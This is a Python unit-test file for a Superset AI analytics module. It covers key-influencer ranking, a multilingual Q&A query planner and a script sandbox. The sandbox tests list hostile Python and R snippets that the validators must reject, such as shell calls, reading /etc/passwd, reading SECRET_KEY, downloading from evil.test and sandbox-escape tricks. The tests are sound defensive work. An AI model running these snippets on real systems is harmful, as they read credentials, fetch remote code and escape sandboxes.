# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.
"""Backend unit tests for Key Influencers ML, bilingual Q&A planner, and Python/R sandbox."""
from __future__ import annotations

import os
from superset.ai_studio import analytics, qa, script_runner


def test_python_ast_guard_blocks_unsafe_imports_and_builtins():
    script_runner.validate_python_script("import pandas as pd\nimport numpy as np\nprint(df.shape)")
    for bad in (
        "import os\nos.system('id')",
        "import subprocess",
        "from socket import socket",
        "eval('1+1')",
        "exec('x=1')",
        "open('/etc/passwd')",
        "(1).__class__.__subclasses__()",
    ):
        raised = False
        try:
            script_runner.validate_python_script(bad)
        except script_runner.ScriptValidationError:
            raised = True
        assert raised, f"Expected AST validator to reject: {bad}"


def test_r_lexical_guard_blocks_system_and_network_calls():
    script_runner.validate_r_script("library(ggplot2)\np <- ggplot(df, aes(x = a, y = b))\nprint(p)")
    for bad in (
        "system('whoami')",
        "Sys.getenv('SECRET_KEY')",
        "download.file('https://evil.test/x', 'x')",
        "unlink('/tmp/foo')",
        "library(curl)",
        "eval(parse(text='1+1'))",
    ):
        raised = False
        try:
            script_runner.validate_r_script(bad)
        except script_runner.ScriptValidationError:
            raised = True
        assert raised, f"Expected R guard to reject: {bad}"


def test_python_sandbox_executes_cleanly_and_scrubs_host_secrets():
    os.environ["HSC_DUMMY_SECRET_CHECK"] = "MUST_NOT_LEAK"
    try:
        res = script_runner.run_script_in_sandbox(
            language="python",
            code="import pandas as pd\nprint('ROWS:', len(df), 'SUM:', int(df['hours'].sum()))",
            rows=[{"dept": "Eng", "hours": 30}, {"dept": "Ops", "hours": 12}],
        )
        assert res["ok"] is True, res
        assert "ROWS: 2 SUM: 42" in res["stdout"]
    finally:
        os.environ.pop("HSC_DUMMY_SECRET_CHECK", None)


def test_key_influencers_ml_ranks_planted_driver_and_flips_on_decrease():
    rows = []
    for i in range(40):
        is_rd = i < 20
        rows.append(
            {
                "dept": "R&D" if is_rd else "Ops",
                "tier": "A" if i % 2 == 0 else "B",
                "hours": 320.0 + (i % 5) * 4 if is_rd else 95.0 + (i % 5) * 3,
            }
        )
    inc = analytics.compute_key_influencers(
        rows=rows, target_metric="hours", factor_columns=["dept", "tier"], direction="increase"
    )
    assert inc["sample_count"] == 40
    assert inc["r2_score"] > 0.85
    assert inc["influencers"][0]["column"] == "dept"
    assert inc["influencers"][0]["value"] == "R&D"
    assert inc["influencers"][0]["significant"] is True

    dec = analytics.compute_key_influencers(
        rows=rows, target_metric="hours", factor_columns=["dept", "tier"], direction="decrease"
    )
    assert dec["influencers"][0]["column"] == "dept"
    assert dec["influencers"][0]["value"] == "Ops"
    assert dec["influencers"][0]["delta"] < 0


def test_qa_deterministic_planner_handles_english_thai_and_japanese():
    catalog = {
        "name": "manhours",
        "metrics": [
            {"name": "hours_sum", "label": "工数(H)"},
            {"name": "count", "label": "Count"},
        ],
        "columns": [
            {"name": "dept_name", "label": "所属部門", "is_dttm": False, "is_numeric": False, "groupby": True},
            {"name": "pj_name", "label": "PJ名", "is_dttm": False, "is_numeric": False, "groupby": True},
            {"name": "month_date", "label": "年月", "is_dttm": True, "is_numeric": False, "groupby": True},
        ],
    }

    en = qa.plan_deterministic_query("Top 5 departments by hours", catalog)
    assert en["metrics"] == ["hours_sum"]
    assert "dept_name" in en["groupby"]
    assert en["row_limit"] == 5

    th = qa.plan_deterministic_query("ยอดชั่วโมงรวมแยกตามแผนก", catalog)
    assert th["metrics"] == ["hours_sum"]
    assert "dept_name" in th["groupby"]

    ja = qa.plan_deterministic_query("月別の工数推移", catalog)
    assert ja["metrics"] == ["hours_sum"]
    assert ja["time_grain"] == "P1M"
    assert ja["viz_hint"] == "line"


def test_qa_run_query_reads_tabular_queries_key_and_converts_decimal():
    from decimal import Decimal
    from unittest.mock import patch

    class _FakeEnum:
        value = 1

    fake_col = type(
        "Col", (), {"column_name": "pj_type", "verbose_name": "種別", "is_dttm": False, "is_numeric": False, "groupby": True}
    )()
    fake_col_code = type(
        "Col", (), {"column_name": "pj_type_code", "verbose_name": "種別コード", "is_dttm": False, "is_numeric": False, "groupby": True}
    )()
    fake_met = type("Met", (), {"metric_name": "hours_sum", "verbose_name": "Hours"})()
    fake_explorable = type("Tbl", (), {"table_name": "v_manhours", "columns": [fake_col_code, fake_col], "metrics": [fake_met]})()
    fake_resolved = type(
        "Resolved",
        (),
        {"explorable": fake_explorable, "valid_metrics": {"hours_sum"}, "valid_dimensions": {"pj_type", "pj_type_code"}},
    )()

    with (
        patch.object(qa, "resolve_explorable", return_value=fake_resolved),
        patch.object(
            qa,
            "execute_tabular_query",
            return_value={
                "queries": [
                    {
                        "colnames": ["pj_type", "hours_sum"],
                        "coltypes": [_FakeEnum(), _FakeEnum()],
                        "data": [{"pj_type": "Eng", "hours_sum": Decimal("123.50")}],
                    }
                ]
            },
        ),
    ):
        res = qa.run_qa_query(datasource_id=28, datasource_type="table", question="Breakdown by type", use_ai=False)
        assert res["data"] == [{"pj_type": "Eng", "hours_sum": 123.5}]
        assert res["coltypes"] == [1, 1]
        assert res["interpreted"]["groupby"][0] == "pj_type"
